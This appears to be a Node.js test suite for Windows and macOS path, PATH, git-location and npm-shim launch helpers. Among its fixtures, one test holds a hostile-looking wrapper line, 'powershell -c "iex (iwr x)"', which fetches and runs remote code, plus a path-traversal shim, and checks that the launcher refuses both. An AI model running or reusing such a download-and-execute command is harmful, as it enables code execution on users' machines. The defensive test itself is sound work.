// Plan §0 portable fixtures and §2 path/launch helpers. Pure cases run everywhere through an injected platform and
// fake file probes; cases that need the real OS run on the host they describe and are skipped elsewhere.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { closeSync, mkdirSync, mkdtempSync, openSync, readFileSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs';
import { devNull, tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import {
  devNullFor, envGet, gitDevNull, envKey, executableCandidates, findExecutable, findGitExecutable, gitLocations, parseNpmCmdShim, pathDirs,
  pathExts, resolveLaunch, splitPath,
} from '../src/platform.js';
import { windowsFallbackDirs } from '../src/providers.js';

const win = process.platform === 'win32';
const files = list => {
  const set = new Set(list.map(f => f.toLowerCase()));
  return file => set.has(file.toLowerCase());
};

test('PATH splitting uses the platform delimiter; drive letters, spaces and quotes survive', () => {
  const value = 'C:\\Program Files\\nodejs\\;"C:\\Users\\Example User\\AppData\\Roaming\\npm";;relative\\bin;D:\\tools';
  assert.deepEqual(splitPath(value, 'win32'), ['C:\\Program Files\\nodejs\\', 'C:\\Users\\Example User\\AppData\\Roaming\\npm', 'D:\\tools']);
  // The same string on POSIX is one (relative) entry split on ':' only.
  assert.deepEqual(splitPath('/usr/bin:/opt/my tools/bin::rel', 'darwin'), ['/usr/bin', '/opt/my tools/bin']);
  assert.deepEqual(splitPath('C:\\a;C:\\b', 'darwin'), []);
});

test('Path is looked up case-insensitively on Windows only', () => {
  const env = { Path: 'C:\\Windows\\System32;C:\\Git\\cmd', PATHEXT: '.EXE;.CMD' };
  assert.equal(envKey(env, 'PATH', 'win32'), 'Path');
  assert.equal(envGet(env, 'path', 'win32'), env.Path);
  assert.deepEqual(pathDirs(env, 'win32'), ['C:\\Windows\\System32', 'C:\\Git\\cmd']);
  assert.equal(envKey(env, 'PATH', 'darwin'), undefined, 'POSIX keys stay exact');
  assert.deepEqual(pathDirs(env, 'darwin'), []);
  assert.equal(envGet({ PATH: '/bin' }, 'PATH', 'darwin'), '/bin');
});

test('PATHEXT: defaults, order, junk entries and names that already carry an extension', () => {
  assert.deepEqual(pathExts({}, 'win32'), ['.com', '.exe', '.bat', '.cmd']);
  assert.deepEqual(pathExts({ PathExt: '.EXE;;.CMD; .Ps1 ;bad;.JS' }, 'win32'), ['.exe', '.cmd', '.ps1', '.js']);
  assert.deepEqual(pathExts({ PATHEXT: '.EXE' }, 'darwin'), ['']);
  const dir = 'C:\\Program Files\\Claude';
  assert.deepEqual(executableCandidates(dir, 'claude', { env: { PATHEXT: '.EXE;.CMD' }, platform: 'win32' }),
    ['C:\\Program Files\\Claude\\claude.exe', 'C:\\Program Files\\Claude\\claude.cmd']);
  assert.deepEqual(executableCandidates(dir, 'claude.exe', { env: { PATHEXT: '.EXE;.CMD' }, platform: 'win32' }), ['C:\\Program Files\\Claude\\claude.exe']);
  assert.deepEqual(executableCandidates('/usr/bin', 'claude', { platform: 'darwin' }), ['/usr/bin/claude']);
});

test('findExecutable walks PATH in order and prefers .exe over .cmd in the same folder', () => {
  const env = { Path: 'C:\\empty;C:\\Users\\Example User\\AppData\\Roaming\\npm;C:\\other', PATHEXT: '.COM;.EXE;.BAT;.CMD' };
  const isFile = files([
    'C:\\Users\\Example User\\AppData\\Roaming\\npm\\codex.cmd',
    'C:\\Users\\Example User\\AppData\\Roaming\\npm\\codex.ps1',
    'C:\\other\\codex.exe',
    'C:\\other\\agy.exe',
    'C:\\other\\agy.cmd',
  ]);
  assert.equal(findExecutable('codex', { env, platform: 'win32', isFile }).toLowerCase(), 'c:\\users\\example user\\appdata\\roaming\\npm\\codex.cmd');
  assert.equal(findExecutable('agy', { env, platform: 'win32', isFile }).toLowerCase(), 'c:\\other\\agy.exe');
  assert.equal(findExecutable('missing', { env, platform: 'win32', isFile }), null);
});

test('git: Git for Windows install locations first, then PATH (git.exe only)', () => {
  const env = { ProgramFiles: 'C:\\Program Files', 'ProgramFiles(x86)': 'C:\\Program Files (x86)', LOCALAPPDATA: 'C:\\Users\\Example User\\AppData\\Local', Path: 'D:\\PortableGit\\cmd' };
  assert.deepEqual(gitLocations({ env, platform: 'win32' }), [
    'C:\\Program Files\\Git\\cmd\\git.exe', 'C:\\Program Files\\Git\\bin\\git.exe',
    'C:\\Program Files (x86)\\Git\\cmd\\git.exe', 'C:\\Program Files (x86)\\Git\\bin\\git.exe',
    'C:\\Users\\Example User\\AppData\\Local\\Programs\\Git\\cmd\\git.exe',
  ]);
  assert.equal(findGitExecutable({ env, platform: 'win32', isFile: files(['C:\\Program Files (x86)\\Git\\cmd\\git.exe', 'D:\\PortableGit\\cmd\\git.exe']) }),
    'C:\\Program Files (x86)\\Git\\cmd\\git.exe');
  assert.equal(findGitExecutable({ env, platform: 'win32', isFile: files(['D:\\PortableGit\\cmd\\git.exe']) }).toLowerCase(), 'd:\\portablegit\\cmd\\git.exe');
  assert.equal(findGitExecutable({ env, platform: 'win32', isFile: files(['D:\\PortableGit\\cmd\\git.cmd']) }), null, 'a git.cmd wrapper is refused');
  assert.deepEqual(gitLocations({ platform: 'darwin' }), ['/usr/bin/git', '/opt/homebrew/bin/git', '/usr/local/bin/git']);
});

test('Windows CLI fallback folders: npm global prefix, user bins, per-user Programs', () => {
  assert.deepEqual(windowsFallbackDirs({ APPDATA: 'C:\\Users\\Example User\\AppData\\Roaming', LocalAppData: 'C:\\Users\\Example User\\AppData\\Local', USERPROFILE: 'C:\\Users\\Example User' }), [
    'C:\\Users\\Example User\\AppData\\Roaming\\npm', 'C:\\Users\\Example User\\.local\\bin', 'C:\\Users\\Example User\\AppData\\Local\\Programs',
  ]);
  assert.deepEqual(windowsFallbackDirs({ APPDATA: 'relative' }), []);
});

// The shim npm (cmd-shim) writes for a global install, with CRLF line endings as on disk.
const npmShim = [
  '@ECHO off', 'GOTO start', ':find_dp0', 'SET dp0=%~dp0', 'EXIT /b', ':start', 'SETLOCAL', 'CALL :find_dp0', '',
  'IF EXIST "%dp0%\\node.exe" (', '  SET "_prog=%dp0%\\node.exe"', ') ELSE (', '  SET "_prog=node"', '  SET PATHEXT=%PATHEXT:;.JS;=;%', ')', '',
  'endLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & "%_prog%"  "%dp0%\\node_modules\\@openai\\codex\\bin\\codex.js" %*', '',
].join('\r\n');

test('npm .cmd shim (CRLF) resolves to node <entrypoint>; spaces and drive letters kept', () => {
  const shim = 'C:\\Users\\Example User\\AppData\\Roaming\\npm\\codex.cmd';
  const entry = 'C:\\Users\\Example User\\AppData\\Roaming\\npm\\node_modules\\@openai\\codex\\bin\\codex.js';
  assert.equal(parseNpmCmdShim(npmShim, shim), entry);
  const launch = resolveLaunch(shim, { platform: 'win32', readFile: () => npmShim, isFile: files([entry]), execPath: 'C:\\Program Files\\nodejs\\node.exe' });
  assert.deepEqual(launch, { ok: true, command: 'C:\\Program Files\\nodejs\\node.exe', args: [entry], shim });
  // A node.exe beside the shim wins (cmd-shim's own rule).
  const local = resolveLaunch(shim, { platform: 'win32', readFile: () => npmShim, isFile: files([entry, 'C:\\Users\\Example User\\AppData\\Roaming\\npm\\node.exe']) });
  assert.equal(local.command, 'C:\\Users\\Example User\\AppData\\Roaming\\npm\\node.exe');
  // node_modules\.bin shims point one level up.
  const binShim = 'D:\\work\\proj\\node_modules\\.bin\\claude.cmd';
  const binText = npmShim.replace('%dp0%\\node_modules\\@openai\\codex\\bin\\codex.js', '%dp0%\\..\\@anthropic-ai\\claude-code\\cli.js');
  assert.equal(parseNpmCmdShim(binText, binShim), 'D:\\work\\proj\\node_modules\\@anthropic-ai\\claude-code\\cli.js');
});

test('wrappers that are not a standard npm shim, .bat and .ps1 are refused with a reason; .exe runs directly', () => {
  const opts = text => ({ platform: 'win32', readFile: () => text, isFile: () => true });
  assert.deepEqual(resolveLaunch('C:\\Program Files\\Claude\\claude.exe', opts('')), { ok: true, command: 'C:\\Program Files\\Claude\\claude.exe', args: [] });
  for (const [file, text, pattern] of [
    ['C:\\bin\\evil.cmd', '@echo off\r\npowershell -c "iex (iwr x)" %*\r\n', /not a standard npm shim/],
    ['C:\\bin\\escape.cmd', npmShim.replace('%dp0%\\node_modules\\@openai\\codex\\bin\\codex.js', '%dp0%\\..\\..\\Windows\\evil.js'), /not a standard npm shim/],
    ['C:\\bin\\notjs.cmd', npmShim.replace('codex.js', 'codex.exe'), /not a standard npm shim/],
    ['C:\\bin\\run.bat', '', /bat script/],
    ['C:\\bin\\run.ps1', '', /ps1 script/],
    ['C:\\bin\\run', '', /not a Windows executable/],
  ]) {
    const out = resolveLaunch(file, opts(text));
    assert.equal(out.ok, false, file);
    assert.equal(out.code, 'unsupported-wrapper', file);
    assert.match(out.reason, pattern, file);
  }
  const missing = resolveLaunch('C:\\bin\\codex.cmd', { platform: 'win32', readFile: () => npmShim, isFile: () => false });
  assert.match(missing.reason, /missing script/);
  const unreadable = resolveLaunch('C:\\bin\\codex.cmd', { platform: 'win32', readFile: () => { throw new Error('EBUSY'); } });
  assert.match(unreadable.reason, /Could not read/);
  assert.deepEqual(resolveLaunch('/usr/local/bin/claude', { platform: 'darwin' }), { ok: true, command: '/usr/local/bin/claude', args: [] });
});

test('null device: os.devNull matches the platform helper; git gets NUL on Windows', () => {
  assert.equal(devNullFor(process.platform), devNull);
  assert.equal(gitDevNull('win32'), 'NUL');
  assert.equal(gitDevNull('darwin'), '/dev/null');
  assert.equal(devNullFor('win32'), '\\\\.\\nul');
  assert.equal(devNullFor('darwin'), '/dev/null');
});

function hasGit() {
  try { execFileSync('git', ['--version'], { stdio: 'ignore' }); return true; } catch { return false; }
}

test('CRLF and core.autocrlf: MBA git env ignores a global autocrlf; CRLF bytes round-trip unchanged', { skip: !hasGit() && 'git not installed' }, async t => {
  const { gitEnv } = await import('../src/gitrepo.js');
  const home = mkdtempSync(join(tmpdir(), 'MBA crlf home '));
  const repo = join(home, 'repo with space');
  t.after(() => rmSync(home, { recursive: true, force: true }));
  mkdirSync(repo);
  writeFileSync(join(home, '.gitconfig'), '[core]\n\tautocrlf = true\n');
  const userEnv = { ...process.env, HOME: home, USERPROFILE: home, GIT_CONFIG_NOSYSTEM: '1' };
  delete userEnv.GIT_CONFIG_GLOBAL;
  assert.equal(execFileSync('git', ['config', '--get', 'core.autocrlf'], { cwd: home, env: userEnv, encoding: 'utf8' }).trim(), 'true');
  assert.equal(gitEnv.GIT_CONFIG_GLOBAL, gitDevNull());
  const env = { ...gitEnv, HOME: home, USERPROFILE: home };
  // `git config --get` exits 1 when the key is unset.
  assert.throws(() => execFileSync('git', ['config', '--get', 'core.autocrlf'], { cwd: home, env, stdio: 'ignore' }),
    error => error.status === 1, 'GIT_CONFIG_GLOBAL=os.devNull hides the user global config');
  const g = (...args) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@x', ...args], { cwd: repo, env, encoding: 'utf8' });
  g('-c', `core.hooksPath=${gitDevNull()}`, 'init', '-q');
  const crlf = 'line one\r\nline two\r\n';
  writeFileSync(join(repo, 'a.txt'), crlf);
  g('add', 'a.txt');
  g('commit', '-qm', 'crlf');
  assert.equal(g('cat-file', '-p', 'HEAD:a.txt'), crlf, 'no autocrlf normalisation under the MBA git env');
  rmSync(join(repo, 'a.txt'));
  g('checkout', '--', 'a.txt');
  assert.equal(readFileSync(join(repo, 'a.txt'), 'utf8'), crlf);
});

test('long paths (> 260 characters) can be created, read and removed', t => {
  const root = mkdtempSync(join(tmpdir(), 'MBA long '));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  let dir = root;
  while (dir.length < 300) dir = join(dir, 'segment-with-a-fairly-long-name');
  mkdirSync(dir, { recursive: true });
  const file = join(dir, 'plan file.md');
  assert.ok(file.length > 260);
  writeFileSync(file, '# plan\n');
  assert.equal(readFileSync(file, 'utf8'), '# plan\n');
  rmSync(root, { recursive: true, force: true });
});

test('symlinks: allowed on macOS; on Windows without privilege the EPERM limit is reported, not hidden', t => {
  const root = mkdtempSync(join(tmpdir(), 'MBA link '));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  writeFileSync(join(root, 'target.txt'), 'x');
  try {
    symlinkSync(join(root, 'target.txt'), join(root, 'link.txt'), 'file');
    assert.equal(readFileSync(join(root, 'link.txt'), 'utf8'), 'x');
  } catch (error) {
    assert.ok(win, `symlink failed off Windows: ${error.code}`);
    assert.equal(error.code, 'EPERM', 'Windows without Developer Mode/admin refuses file symlinks with EPERM');
  }
});

test('locked handles (Windows): a file held open without delete sharing cannot be removed until it is closed', { skip: !win && 'Windows-only file locking' }, t => {
  const root = mkdtempSync(join(tmpdir(), 'MBA lock '));
  t.after(() => rmSync(root, { recursive: true, force: true, maxRetries: 5 }));
  const file = join(root, 'held.txt');
  writeFileSync(file, 'x');
  // PowerShell opens the file with FileShare.None and holds it while we try to delete it.
  const ps = join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe');
  const script = `$f = [System.IO.File]::Open('${file.replace(/'/g, "''")}', 'Open', 'Read', 'None'); [Console]::Out.WriteLine('held'); [Console]::In.ReadLine() | Out-Null; $f.Close()`;
  const { spawn } = process.getBuiltinModule('node:child_process');
  const child = spawn(ps, ['-NoProfile', '-NonInteractive', '-Command', script], { stdio: ['pipe', 'pipe', 'ignore'], windowsHide: true, shell: false });
  return new Promise((resolve, reject) => {
    child.stdout.once('data', () => {
      try {
        assert.throws(() => unlinkSync(file), error => ['EBUSY', 'EPERM'].includes(error.code));
        child.stdin.end('\n');
        child.once('exit', () => {
          try {
            unlinkSync(file);
            resolve();
          } catch (error) { reject(error); }
        });
      } catch (error) {
        child.kill();
        reject(error);
      }
    });
    child.once('error', reject);
  });
});

test('locked handles (any OS): our own open handle does not block cleanup after close', t => {
  const root = mkdtempSync(join(tmpdir(), 'MBA handle '));
  t.after(() => rmSync(root, { recursive: true, force: true, maxRetries: 5 }));
  const file = join(root, 'a.txt');
  writeFileSync(file, 'x');
  const fd = openSync(file, 'r');
  closeSync(fd);
  rmSync(root, { recursive: true, force: true, maxRetries: 5 });
});
